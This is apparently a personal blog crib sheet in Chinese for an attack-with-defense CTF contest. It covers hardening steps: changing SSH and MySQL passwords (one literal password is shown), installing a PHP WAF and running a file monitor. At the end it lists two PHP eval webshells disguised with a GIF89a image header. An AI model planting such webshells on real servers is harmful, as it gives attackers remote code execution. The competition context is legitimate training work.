---
title: awd
date: 2025-10-09 12:55:00
tags:
---



ssh登录到服务器，直接修改密码

```
passwd
856413aSF!
```

用xftp连接到服务器，把html传输下来

```
cd /tmp
mkdir 111
把look.so、zway.php以defense传输过去
```

启动看鸟

```sh
同理没权限先加权限
然后
php zway.php --install /var/www/html
然后设置waf密码
http://服务器ip:端口/?zway=ui
856413aSF!
然后开启配置
```

启动文件监控

```
先看一下有没有执行权限
ls -l
没有执行权限就+x
chmod +x ./defense
./defense -file /var/www/html -backfile /tmp/7777 -kill
```



修改 mysql密码

mysql MySQL 5.7.6之后

```
mysql -h 远程服务器IP地址 -u 用户名 -p

-- 语法：ALTER USER '用户名'@'允许登录的主机' IDENTIFIED BY '新密码';
ALTER USER 'root'@'localhost' IDENTIFIED BY 'new_password';

刷新权限
FLUSH PRIVILEGES;

systemctl restart mysql

```

 MySQL 5.7.6 之前

```
-- 登录后执行
SET PASSWORD FOR '用户名'@'主机' = PASSWORD('新密码');

-- 示例：修改root本地登录密码
SET PASSWORD FOR 'root'@'localhost' = PASSWORD('new_password');

-- 刷新权限
FLUSH PRIVILEGES;

systemctl restart mysqld
```

### 







🐎

```php
GIF89a
<?php
@eval($_POST['ccc']);
?>
```

```php+HTML
GIF89a
<script language='php'>
@eval($_POST['c']);
</script>
```

